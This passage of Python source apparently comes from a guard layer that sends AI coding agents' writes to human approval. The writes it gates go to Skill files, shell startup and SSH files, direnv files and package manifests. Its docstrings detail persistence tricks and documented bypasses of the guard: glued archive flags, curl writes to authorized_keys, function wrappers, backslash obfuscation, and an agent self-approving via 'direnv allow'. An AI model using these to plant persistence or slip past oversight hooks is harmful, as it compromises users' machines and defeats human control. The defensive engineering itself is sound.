    ``SKILL_DIR_RE`` — see the Edit/Write/MCP branch below, which checks both,
    not ``SKILL_PATH_RE`` alone) is a genuine superset of it: ``SKILL_DIR_RE``
    matches the bare ``.claude/skills`` directory regardless of the filename
    that follows, so it reaches every file under an ``aegis-*`` skill's own
    directory, not just the one literally named ``SKILL.md``. (QA correction,
    independent design review: an earlier draft checked only ``SKILL_PATH_RE``
    in this branch, so the "superset" claim was true only for the literal
    ``SKILL.md`` filename — an MCP-tool write to e.g. `.claude/skills/aegis-
    status/scripts/helper.py` fell through BOTH self-protect's EDIT/WRITE-only
    check and this guard's SKILL_PATH_RE-only check, unguarded. Folding
    ``SKILL_DIR_RE`` into this branch too — the same regex the shell branch
    already used — closes it, and doubles as the fix for a second, independently
    found gap: a bundled resource file authored via a plain Edit/Write, not a
    shell heredoc, previously had zero coverage even for a THIRD-PARTY skill,
    despite the module docstring's threat model explicitly citing bundled
    scripts.) That broadened overlap with ``aegis-*`` is still safe by RULE
    ORDER, not a carve-out: ``rule_self_protect`` (never-escapable) runs before
    this guard in ``_CORE_RULES`` and returns first for every Edit/Write and
    shell write-verb case it already claims for ``aegis-*``, so this guard's
    own weaker, escapable opinion on those same paths is never reached; the
    cases self-protect's own EDIT/WRITE branch does NOT check at all — an
    MCP-filesystem-tool write (``ActionClass.MCP``, not EDIT/WRITE) to
    anything under an ``aegis-*`` skill directory — now fall through to and
    ARE fully caught by this guard instead, a disclosed net GAIN in coverage
    there, not a conflict.

    Same reasoning applies to the shell branch below: self-protect's broad
    ``CONFIG_DIR_RE`` match already denies, non-escapably, any shell
    delete/redirect/copy/in-place-edit anywhere under ``.claude/`` (including
    ``.claude/skills/aegis-*``) — but NOT an archive/sync-tool placement
    (``rsync``/``tar``/``unzip``/``install -m``), a write shape self-protect's
    own shell branch has never checked for ANY of its ``.claude`` surface. This
    guard's ``ARCHIVE_SYNC_VERB_RE`` check closes that gap incidentally for the
    ``.claude/skills`` subtree specifically (both third-party and ``aegis-*``),
    though self-protect's own identical gap for the rest of ``.claude`` is a
    separate, undisclosed-here issue, not this guard's to fix.

    Config (``policy.skills_protect``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate — a repo's
    own CI-authored skill sync, say). Defaults to ``ask`` for the same reason
    ``rule_agent_def_protect``/``rule_ci_workflow_protect``/
    ``rule_git_hooks_protect`` do: authoring or editing a skill is routine,
    sanctioned dev work, unlike e.g. planting an MCP server.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form, or
    the env toggle ``AEGIS_ALLOW_SKILLS=1`` set by the orchestrator/human
    before launch for the Edit/Write/MCP-tool form. A spawned agent cannot set
    its own env for a hook invocation it doesn't control, so neither path is
    agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a path-string match on the fixed ``SKILL.md`` filename OR a bare
    ``.claude/skills`` directory reference (``SKILL_PATH_RE``/``SKILL_DIR_RE``,
    both checked in every branch below, not just the shell one) plus
    ``ARCHIVE_SYNC_VERB_RE`` for the archive/sync bypass and
    ``skill_find_hit``/``SKILL_FIND_PREDICATE_RE`` for the ``find``-indirection
    bypass (mirroring ``AGENT_DEF_DIR_RE``/``AGENT_DEF_FIND_PREDICATE_RE``
    exactly); nesting past 4 levels under a skill's own directory evading
    ``SKILL_PATH_RE``'s filename form still gets caught by ``SKILL_DIR_RE``'s
    bare-directory match regardless of nesting depth or filename; a direct
    fetch-to-file write (closed instead by ``rule_fetch_to_file_protect``,
    which reuses ``SKILL_PATH_RE`` the same way it reuses every other sibling
    guard's own path regex — ``SKILL_DIR_RE`` is deliberately NOT added there,
    matching every sibling guard's identical choice not to reuse its own
    *_DIR_RE backstop for that guard, since a bare directory match with no
    verb requirement at all would make an ordinary, unrelated fetch that
    merely happens to write somewhere near a `.claude/skills` mention false-ASK
    far too easily); and a shell command that computes the target path
    indirectly across separate variable assignments — the same disclosed gap
    ``rule_self_protect``/``rule_agent_def_protect`` already carry.

    Two further gaps, independent adversarial bypass-hunting review, confirmed
    real and reproduced against actual `tar`/`unzip` binaries, but INHERITED
    from patterns this guard reuses unchanged rather than introduced by it, so
    left disclosed here rather than fixed in this guard alone (a real fix
    needs to touch the shared `_AGENT_DEF_ROOT` boundary class and
    `ARCHIVE_SYNC_VERB_RE` themselves, which `rule_agent_def_protect` also
    relies on — a cross-cutting change out of scope for a single new guard):
    (1) an archive/sync tool's destination flag GLUED directly to the path
    with no space (`tar xf payload.tar -C.claude/skills/`, `unzip payload.zip
    -d.claude/skills/`, `7z x payload.7z -o.claude/skills/` — 7z's own docs
    show `-oDIR` as the canonical, not merely alternate, form) defeats both
    `SKILL_DIR_RE` and `SKILL_PATH_RE`: the boundary group both patterns
    inherit from `_AGENT_DEF_ROOT` requires a real separator immediately
    before `.claude`, and a glued flag's own trailing letter never supplies
    one — the identical "majority of targets need a preceding boundary"
    shape `rule_fetch_to_file_protect`'s own `_fetch_normalize_glued_dest`
    exists to fix for curl/wget, never extended to archive-tool destination
    flags for this or any sibling guard's directory backstop; (2)
    ``ARCHIVE_SYNC_VERB_RE`` itself has no alternative for `unrar`, `cpio`,
    PowerShell `Expand-Archive`, or Windows `xcopy`/`robocopy` — real,
    ordinary archive/copy tools it simply never learned."""
    cfg = getattr(policy, "skills_protect", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p or not (patterns.SKILL_PATH_RE.search(p) or patterns.SKILL_DIR_RE.search(p)):
            return None
        if os.environ.get("AEGIS_ALLOW_SKILLS") or _skills_allowed_by_policy(cfg, p):
            return None
        would = Decision(action, "skills-protect",
                         f"Claude Code Skill file '{p}' is being written — its "
                         "SKILL.md description is folded into every future session's "
                         "context, unattended, and the model can select and run the "
                         "skill's body (or a bundled script/resource file this touches) "
                         "with no explicit per-invocation approval. Review the change, "
                         "then confirm with AEGIS_ALLOW_SKILLS=1; a spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "skills-protect-monitor")
            return None
        return would

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        names_target = bool(patterns.SKILL_PATH_RE.search(cmd)
                             or patterns.SKILL_DIR_RE.search(cmd)
                             or patterns.skill_find_hit(cmd))
        touches_target = names_target and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(cmd))
        if not touches_target:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_SKILLS")
                or _skills_allowed_by_policy(cfg, _cmd(ev))):
            return None
        would = Decision(action, "skills-protect",
                         "A Claude Code Skill definition is being modified from a "
                         "shell — its description is folded into every future "
                         "session's context, unattended. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_SKILLS=1; a spawned "
                         "agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "skills-protect-monitor")
            return None
        return would
    return None


# ---- shell-startup / SSH persistence protection: escapable with human confirm --
def _shell_persist_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_shell_persist_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a shell startup/profile file (``~/.bashrc``,
    ``~/.zshrc``, ``~/.profile``, ``~/.bash_aliases``, ``~/.xprofile``, fish's
    ``config.fish``, ``/etc/profile.d/*.sh``, a PowerShell ``$PROFILE``, ...)
    or an SSH persistence target (``~/.ssh/authorized_keys``, ``~/.ssh/rc``,
    ``~/.ssh/environment``, ``~/.ssh/config``, ``/etc/ssh/sshd_config``,
    ``/etc/ssh/ssh_config``, and their ``Include``d drop-in directories
    ``/etc/ssh/sshd_config.d/*.conf``/``/etc/ssh/ssh_config.d/*.conf``).

    The shell-startup half is reached by no existing guard at all:
    ``rule_mcp_config_protect``/``rule_ci_workflow_protect``/
    ``rule_git_hooks_protect``/``rule_agent_def_protect`` all fire on a session
    start, a CI run, or a git operation — none of them fire on the single most
    common human action there is, opening a new terminal. A shell startup file
    executes arbitrary code, with the human's full privileges, every time they
    open an interactive shell from now on — unlike ``CLAUDE.md`` this isn't
    even specific to an agentic coding session.

    NOT new coverage for most of the SSH half: ``rule_containment``'s
    ``CRED_RE`` already denies, non-escapably, ANY shell/Edit/Write/MCP action
    whose text contains a `.ssh` path segment preceded by a `/`/`\\` — which
    matches ``~/.ssh/authorized_keys``/``~/.ssh/config`` in their ordinary,
    absolute-or-home-relative forms and wins first (containment runs earlier
    in ``BUILTIN_RULES`` and evaluate() is first-deny-wins), so this guard's
    own (weaker, escapable) decision for those two paths never actually
    surfaces in that common case. What IS new: (1) ``/etc/ssh/sshd_config``/
    ``/etc/ssh/ssh_config`` — no dot before "ssh" in that path, so
    ``CRED_RE``'s ``\\.ssh`` alternative never matches it at all; (2) a
    relative reference with NO leading path separator (e.g. the literal
    string ``.ssh/authorized_keys`` as its own shell token, as in
    ``echo x >> .ssh/authorized_keys`` run from ``$HOME``) — ``CRED_RE``
    requires a `/`/`\\` immediately before the dot, but this guard's patterns
    accept whitespace/quote/start-of-string too, so they still catch it where
    containment does not. An appended ``authorized_keys`` entry grants durable
    remote login with no password/agent involvement at all; ``~/.ssh/rc`` runs
    arbitrary shell on every accepted login when sshd's ``PermitUserRC`` is on
    (the common default); a ``ProxyCommand``/``LocalCommand``/
    ``PermitLocalCommand``/``PermitRootLogin`` directive in an SSH config or
    one of its drop-ins runs arbitrary code or grants access on the next
    matching connection — the client/server-side equivalent of a git hook, on
    a different trigger entirely — which is why this guard still declares the
    surface even though containment pre-empts most of the ordinary-path
    traffic through it.

    QA history (independent adversarial review, two parallel rounds): the
    original draft covered only the single top-level ``sshd_config``/
    ``ssh_config`` file, missing the ``Include``d drop-in directories
    (``/etc/ssh/sshd_config.d/*.conf``/``/etc/ssh/ssh_config.d/*.conf``) a
    stock Debian/Ubuntu/RHEL install already assembles its config from —
    fixed by adding both the filename form and a ``SHELL_PERSIST_DIR_RE``
    bare-directory entry for archive/sync-tool coverage. It also missed
    ``~/.ssh/rc``/``~/.ssh/environment`` entirely, the macOS/upstream-zsh
    system file layout (bare ``/etc/zshenv``/``/etc/zprofile``/etc., as
    opposed to the Debian ``/etc/zsh/zshrc`` layout — zsh is the default
    shell on every Mac since Catalina), ``~/.bash_aliases`` (sourced
    unconditionally by a stock Debian/Ubuntu ``.bashrc``, same blast radius as
    editing ``.bashrc`` itself), ``~/.xprofile`` (sourced by lightdm/gdm/sddm
    at the next graphical login), and the PowerShell ISE profile variant —
    all now covered.

    Config (``policy.shell_persist``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate — a repo's
    own trusted dotfile-manager sync, say). Defaults to ``ask`` for the same
    reason ``rule_ci_workflow_protect``/``rule_git_hooks_protect``/
    ``rule_agent_def_protect`` do: editing a shell rc file (a PATH tweak, an
    alias) or an SSH config (adding a Host block) is routine, sanctioned dev
    work, unlike planting an MCP server.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form, or
    the env toggle ``AEGIS_ALLOW_SHELL_PERSIST=1`` set by the orchestrator/
    human before launch for the Edit/Write/MCP-tool form. A spawned agent
    cannot set its own env for a hook invocation it doesn't control, so
    neither path is agent-self-escapable.

    Honest scope: a path-string match, the same denylist trade-offs as every
    other guard in this file. ``SHELL_PERSIST_DIR_RE`` + ``ARCHIVE_SYNC_VERB_RE``
    (reused as-is from ``rule_agent_def_protect`` rather than re-copied — both
    are already generic, path-independent verb patterns with their own ReDoS
    coverage, so reusing them carries less risk than minting a third,
    less-battle-tested copy) close the archive/sync-tool bypass the same way
    they do there. ``SHELL_PERSIST_DIR_RE`` is checked only on the shell
    branch, never the Edit/Write/MCP one — deliberately, matching
    ``GIT_HOOKS_DIR_RE``/``AGENT_DEF_DIR_RE``'s identical precedent: an
    Edit/Write/MCP file-mutation tool always names a specific file, never a
    bare directory, so there is no equivalent of an archive/sync tool's
    directory-only target argument on that branch to catch.

    Known residual gaps, same spirit as every guard in this file: a direct
    fetch-to-file write (``curl -o ~/.ssh/authorized_keys ...``, ``wget -O
    ...``) with no verb any of the five write-verb checks recognizes — the
    same inherited gap ``rule_ci_workflow_protect``/``rule_git_hooks_protect``/
    ``rule_agent_def_protect`` already disclose, not new or worse here; the
    bare filename ``config`` under ``~/.ssh/`` and the bare words
    ``profile``/``profile.ps1``/``rc``/``environment`` are deliberately
    excluded from the ``find``-indirection fallback (too generic — see
    ``patterns.py``'s own note on this guard's patterns); a shell command that
    computes the target path indirectly across separate variable assignments
    (a `for`/`xargs` loop or `basename`/`dirname` reconstruction) is not
    covered, the same disclosed gap every other guard in this file carries;
    an MCP tool naming its target argument outside ``_path()``'s recognized
    key list is missed the same way it is for every other ``_path()``-based
    guard in this file (not unique or worse here — a shared limitation of the
    helper itself, out of this guard's scope to fix); an environment-variable
    override that RELOCATES where a shell looks for its startup file —
    fish's ``$XDG_CONFIG_HOME`` (defaults to ``~/.config``), zsh's
    ``$ZDOTDIR`` (defaults to ``$HOME``) — is not covered when set to a
    directory this guard's patterns don't otherwise recognize (QA finding,
    independent adversarial review, round 2): the actual target file is only
    knowable by resolving an environment variable's value, the same
    "computed indirectly, not a literal path" class of gap every guard in
    this file already accepts for shell-computed paths in general; and, like
    every other guard here, a write-verb only needs to appear ANYWHERE in the
    (de-obfuscated) command alongside the matched path, not adjacent to or
    provably operating on it — a read redirected elsewhere (``cat ~/.bashrc >
    /tmp/backup.txt``) can gate under ``ask`` the same way a real overwrite
    does; the cost is one unnecessary human confirmation, not a missed
    detection, the same accepted direction every sibling guard in this file
    takes.

    QA history (independent adversarial review, round 2 — verification pass
    on the round-1 fixes): confirmed all round-1 fixes correct and regression-
    free, then found a new, systemic bug: every ``/etc/*`` alternative in both
    ``SHELL_RC_PATH_RE`` and ``SSH_PERSIST_PATH_RE`` hardcoded a literal
    single ``/`` between "etc" and the next path component instead of
    ``_SEP`` — so ``/etc//ssh/sshd_config`` (byte-identical to the real path
    as far as the OS is concerned) sailed through every one of them
    undetected, the exact bug class this file's own ``_SEP``/``_WIN_TRIM``
    exist to close elsewhere (``AEGIS_SOURCE_RE``, ``CI_WORKFLOW_PATH_RE``).
    Fixed by routing every ``/etc/*`` alternative through ``_SEP`` instead of
    a literal slash, the same convention those patterns already use — see
    ``patterns.py``'s own comment on this fix for detail."""
    cfg = getattr(policy, "shell_persist", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        rc_hit = bool(p and patterns.SHELL_RC_PATH_RE.search(p))
        ssh_hit = bool(p and patterns.SSH_PERSIST_PATH_RE.search(p))
        if not (rc_hit or ssh_hit):
            return None
        if os.environ.get("AEGIS_ALLOW_SHELL_PERSIST") or _shell_persist_allowed_by_policy(cfg, p):
            return None
        reason = (f"Shell startup file '{p}' is being written — it runs "
                   "automatically, with the human's full privileges, the next "
                   "time they open an interactive shell" if rc_hit else
                   f"SSH persistence target '{p}' is being written — an added "
                   "key or ProxyCommand/LocalCommand directive grants durable "
                   "remote access or runs on the next matching ssh invocation")
        would = Decision(action, "shell-persist-protect",
                         f"{reason}. Review the change, then confirm with "
                         "AEGIS_ALLOW_SHELL_PERSIST=1; a spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "shell-persist-protect-monitor")
            return None
        return would

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        names_target = bool(patterns.SHELL_RC_PATH_RE.search(cmd)
                             or patterns.SSH_PERSIST_PATH_RE.search(cmd)
                             or patterns.SHELL_PERSIST_DIR_RE.search(cmd)
                             or patterns.shell_persist_find_hit(cmd))
        touches_target = names_target and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(cmd))
        if not touches_target:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_SHELL_PERSIST")
                or _shell_persist_allowed_by_policy(cfg, _cmd(ev))):
            return None
        would = Decision(action, "shell-persist-protect",
                         "A shell startup file or SSH persistence target is "
                         "being modified from a shell — it runs automatically, "
                         "unattended, the next time the human opens a shell or "
                         "connects over SSH. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_SHELL_PERSIST=1; "
                         "a spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "shell-persist-protect-monitor")
            return None
        return would
    return None


# ---- direnv .envrc / direnvrc auto-exec-on-cd protection: escapable with human confirm --
def _direnv_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_direnv_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a direnv-managed file (a project ``.envrc``;
    the GLOBAL ``direnvrc`` — ``~/.config/direnv/direnvrc`` / the legacy
    ``~/.direnvrc``; or ``direnv.toml``'s ``[whitelist]``, which pre-trusts
    matching ``.envrc`` paths unconditionally) and block the activation
    commands (``direnv allow``/``direnv permit``/``direnv edit``) that trust
    an untrusted/changed ``.envrc`` with no file write of their own.

    THREAT MODEL: reached by no existing guard at all — direnv (bundled or
    one ``apt``/``brew install`` away, routine in Python/Node/Go dev setups
    for per-project env vars and venv/nvm/asdf activation) auto-SOURCES a
    project's ``.envrc`` as arbitrary bash the next time ANYONE (this agent,
    a teammate, CI via ``direnv exec``) ``cd``s into that directory or a
    descendant of it — no git operation, CI run, or agent-session restart
    needed, the same "fires on the single most common action there is"
    shape ``rule_shell_persist_protect``'s own ``.bashrc`` half already
    covers, but for `cd` rather than opening a new shell, and direnv nests:
    a ``.envrc`` several directories below the project root still fires,
    sourced in addition to its parents'. The GLOBAL ``direnvrc`` is worse:
    it is sourced for EVERY ``.envrc`` on the whole machine, for every
    project, with NO per-file trust check at all — the direnv analog of
    ``~/.bashrc`` itself, but firing on every ``cd`` into ANY direnv-managed
    project rather than only on a new shell.

    What makes this surface distinct from ``rule_shell_persist_protect``'s:
    direnv ships its own defense — an untrusted or changed ``.envrc`` is
    blocked with a loud warning until a human runs ``direnv allow``. But
    that defense is a CLI subcommand an agent can invoke itself, not an OS
    dialog only a human can click — unlike VS Code's one-time "Allow
    Automatic Tasks" prompt, nothing stops a spawned agent from running
    ``direnv allow`` right after planting the payload and defeating direnv's
    own human-in-the-loop check in the same tool call. ``direnv edit`` is the
    same risk under a different name: it opens ``$EDITOR`` and then
    auto-allows on save, so a non-interactive ``$EDITOR`` (a script that
    just exits 0, say) makes it equivalent to an unconditional ``allow``.
    This is why the guard has a file-write half AND an activation-command
    half, the same three-way split ``rule_service_persist_protect`` uses for
    ``systemctl enable``/``launchctl load``.

    Config (``policy.direnv``): ``mode`` (deny|ask|monitor|off, default ask),
    ``allow`` (regexes on the path/command that skip the gate — a repo's own
    trusted ``.envrc`` bootstrap script, say). Defaults to ``ask`` for the
    same reason every sibling ``*_protect`` guard does: editing a project's
    ``.envrc`` to add a `PATH` tweak or a venv activation line is routine,
    sanctioned dev work, unlike planting an MCP server — it just needs a
    human to have actually looked at it before it runs unattended.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_DIRENV=1`` set by the orchestrator/human
    before launch for the Edit/Write/MCP-tool form. A spawned agent cannot
    set its own env for a hook invocation it doesn't control, so neither
    path is agent-self-escapable — the same invariant every escapable guard
    in this file holds. Note this means ``direnv allow``/``direnv permit``
    run BY A HUMAN, after they've reviewed the diff, is exactly the
    confirmation this guard exists to require — the guard does not fire
    twice; it just makes the review actually happen before the trust is
    granted instead of after.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a path assembled indirectly (shell variable concatenation
    across separate assignments, a ``for``/``xargs`` loop, ``basename``/
    ``dirname`` reconstruction) rather than appearing as one contiguous
    literal is not caught; a direct fetch-to-file write (``curl -o .envrc
    ...``, ``wget -O ~/.config/direnv/direnvrc ...``) is caught by none of
    the shell branch's five write-verb checks — the same inherited gap
    ``rule_ci_workflow_protect``/``rule_git_hooks_protect``/
    ``rule_agent_def_protect``/``rule_shell_persist_protect``/
    ``rule_service_persist_protect`` already disclose, not new or worse
    here; an ``$XDG_CONFIG_HOME`` relocation of where the global ``direnvrc``
    lives is not covered when set to a directory this guard's patterns don't
    otherwise recognize — the same "computed indirectly, not a literal path"
    class of gap ``rule_shell_persist_protect``'s own docstring already
    accepts for fish's ``$XDG_CONFIG_HOME``/zsh's ``$ZDOTDIR``; and, unlike
    ``rule_shell_persist_protect``/``rule_service_persist_protect``, this
    guard has no bare-directory ``find_hit``/``DIR_RE`` fallback for an
    archive/sync tool that restores a whole project directory containing an
    ``.envrc`` without ever naming it discretely — deliberately: unlike
    ``.ssh`` or a systemd unit dir, an ``.envrc``'s own parent directory IS
    the project root, too generic a bare-directory signal to gate on without
    flagging nearly every project checkout, the same "too generic" trade-off
    ``SHELL_PERSIST_FIND_RE`` already accepts for the bare words
    "config"/"profile".

    QA history (two independent adversarial reviews, run in parallel, same
    convention ``rule_service_persist_protect``/``rule_git_config_exec_protect``
    used): round A (bypass hunting) found the original draft's file-write
    half covered only the two exec-capable files (``.envrc``/``direnvrc``),
    missing ``direnv.toml``'s ``[whitelist]`` — not itself executable, but
    its ``prefix``/``exact`` entries pre-trust matching ``.envrc`` paths
    UNCONDITIONALLY (direnv's own docs: honored "regardless of contents or
    past usage of `direnv allow`/`direnv deny`"), a strictly MORE dangerous
    primitive than trusting one ``.envrc`` — every future ``.envrc`` under
    the whitelisted prefix auto-runs too, forever, with no further
    per-content check; fixed by adding it to ``DIRENV_PATH_RE`` and the
    ``find``-indirection fragment list (see ``patterns.py``'s own comment on
    this fix). Round A also surfaced three gaps confirmed to be pre-existing
    and SHARED across every literal-substring guard in this file, not new or
    unique to this one (verified against ``rule_service_persist_protect``
    with the equivalent input, same result both times) — disclosed here
    rather than fixed, since a real fix belongs in the shared
    ``normalize.scan_surface``/activation-regex layer every ``*_protect``
    guard builds on, not in one guard's patterns: (1) a bare backslash
    before an ordinary character is removed by bash at parse time (``di\\
    renv`` IS ``direnv``) but ``scan_surface`` only strips quote characters
    and ANSI-C (``$'...'``) escapes, never a bare mid-token backslash, so
    ``echo x >> .e\\nvrc``/``di\\renv allow`` both evade detection the same
    way ``echo x >> ~/.ba\\shrc`` already evades ``rule_shell_persist_protect``
    today; (2) a one-line shell function wrapper (``d() { direnv "$@"; }; d
    allow``) breaks ``DIRENV_ACTIVATE_RE``'s word-adjacency assumption while
    bash still executes the real command — the same gap
    ``SERVICE_ACTIVATE_CMD_RE`` already has for ``s() { systemctl "$@"; }; s
    enable evil.service``; (3) the 200-char non-greedy gap
    ``DIRENV_ACTIVATE_RE`` inherited from ``SERVICE_ACTIVATE_CMD_RE`` is a
    wider fixed bound, not a structural fix, so a single ~220-char padding
    argument still pushes the verb outside it, the exact bug class that
    guard's own docstring already discloses widening (not eliminating) at
    round A of its own QA. Round B (design/consistency) confirmed the
    guard's structure, escape hatches, and registration (``_CORE_RULES``,
    ``Policy``, ``loader.py``, ``skills.py``, README) all match sibling-guard
    convention with no gaps, verified the ``loader.py`` YAML knob wiring
    end-to-end (not just by reading), and confirmed no ReDoS risk on
    adversarial input for any of this guard's new patterns."""
    cfg = getattr(policy, "direnv", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "direnv-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not (p and patterns.DIRENV_PATH_RE.search(p)):
            return None
        if os.environ.get("AEGIS_ALLOW_DIRENV") or _direnv_allowed_by_policy(cfg, p):
            return None
        reason = (f"direnv-managed file '{p}' is being written — it runs as "
                   "arbitrary shell, automatically and unattended, the next "
                   "time anyone `cd`s into this project (or, for the global "
                   "direnvrc, into ANY direnv-managed project on this "
                   "machine)")
        return _finish(Decision(action, "direnv-protect",
                         f"{reason}. Review the change, then confirm with "
                         "AEGIS_ALLOW_DIRENV=1; a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        names_target = bool(patterns.DIRENV_PATH_RE.search(cmd)
                             or patterns.direnv_find_hit(cmd))
        touches_target = names_target and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(cmd))
        activates = bool(patterns.DIRENV_ACTIVATE_RE.search(cmd))
        if not (touches_target or activates):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_DIRENV")
                or _direnv_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("A direnv-managed file is being modified from a shell"
                   if touches_target else
                   "direnv is being told to trust/edit an .envrc, silencing "
                   "its own untrusted-content warning")
        return _finish(Decision(action, "direnv-protect",
                         f"{reason} — it runs automatically, unattended, the "
                         "next time anyone `cd`s into this (or any "
                         "direnv-managed) project. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_DIRENV=1; a "
                         "spawned agent cannot."))
    return None


# ---- package-manifest lifecycle-script / registry-hijack protection ----------
def _package_manifest_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_package_manifest_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting a lifecycle-script hook in a package manifest
    (``package.json``'s ``preinstall``/``install``/``postinstall``/
    ``preuninstall``/``postuninstall``/``prepare``/``prepublish``/
    ``prepublishOnly``, or ``composer.json``'s ``pre-install-cmd``/
    ``post-install-cmd``/``pre-update-cmd``/``post-update-cmd``/
    ``pre-autoload-dump``/``post-autoload-dump``/``pre-package-install``/
    ``post-package-install``/``pre-archive-cmd``/``post-archive-cmd``), or
    redirecting a package registry/index (``.npmrc``, ``.yarnrc``/
    ``.yarnrc.yml``, ``pip.conf``/``pip.ini``, ``.cargo/config.toml``,
    ``pyproject.toml``'s ``[[tool.poetry.source]]``).

    THREAT MODEL: ``rule_install_review`` forces a full read of a manifest
    before an install proceeds — it guards against installing a THIRD PARTY
    package that already carries a malicious lifecycle script. Nothing
    guarded the other direction: an agent (hijacked, prompt-injected, or
    just careless) EDITING a manifest to plant the script itself. A
    lifecycle hook runs with zero confirmation, zero explicit invocation by
    name, on the very next ``npm install``/``npm ci``/``composer install`` —
    by this same agent moments later, a teammate, or an unattended CI
    runner — and reads in a diff as a one-line, routine-looking addition to
    a ``scripts`` object, not as a backdoor. This is the exact mechanism
    behind real supply-chain compromises (eslint-scope, ua-parser-js,
    event-stream all shipped a malicious ``postinstall``). The registry half
    is the same "trusted name, poisoned source" shape ``ci_workflow``/
    ``git_hooks``/``agent_def``/``shell_persist`` all share: silently
    swapping WHERE every future, completely ordinary-looking
    ``npm install lodash`` fetches from.

    Distinct from every other ``*_protect`` guard in this file: those gate
    on PATH alone, because their target files (a CI workflow, a git hook, a
    shell rc file) are rarely touched for benign reasons. ``package.json``/
    ``composer.json``/``pyproject.toml`` are not — they're edited on nearly
    every commit to add a dependency or bump a version. Gating on path alone
    here would fire on almost every routine change and get this guard
    disabled from ask-fatigue, so both the manifest and registry checks also
    require the CONTENT of the edit to name one of a curated, narrow set of
    lifecycle-script/registry keys — names that essentially only ever appear
    in these files for the one reason this guard exists to catch. A benign
    edit adding a "test"/"build"/"start"/"lint" script (requires an explicit
    ``npm run <name>``, never auto-executed) never matches and stays
    allowed.

    Config (``policy.package_manifest``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command that skip the gate
    — a repo's own trusted private-registry setup, say). Defaults to ``ask``
    for the same reason ``ci_workflow``/``git_hooks``/``agent_def``/
    ``shell_persist`` do: a ``postinstall: "patch-package"`` or a private
    Artifactory/Verdaccio registry pin is routine, sanctioned dev work, not
    inherently malicious — it just needs a human to have actually looked at
    it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_PACKAGE_MANIFEST=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    QA history (two independent adversarial reviews, run in parallel): both
    rounds confirmed real bypasses, since fixed — ``pnpm pkg set`` (round A;
    ``NPM_PKG_SET_LIFECYCLE_RE`` hardcoded literal ``npm`` only), a
    jq-piped-through-``sponge`` in-place edit and jq's own ``--arg``
